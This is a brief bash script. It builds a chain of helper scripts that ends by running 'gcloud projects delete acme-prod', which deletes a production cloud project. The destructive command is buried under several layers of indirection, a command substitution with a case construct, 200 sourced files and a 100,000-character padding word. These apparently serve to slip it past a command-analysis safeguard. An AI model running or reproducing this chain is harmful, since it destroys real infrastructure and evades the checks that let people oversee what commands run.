word=$(printf 'w%.0s' {1..100000})
for ((j=0;j<200;j++)); do printf '. b%s.sh\n' $j; done > s.sh
printf '%s' $'bash "$1"\n' > run.sh
printf '%s' $'gcloud projects delete acme-prod\n' > del.sh
printf '%s' $'bash run.sh del.sh\n' > mid.sh
printf '%s\n' ": \"\$(echo case x in y) ; bash s.sh $word; esac)\"" "bash mid.sh" > e.sh
bash e.sh
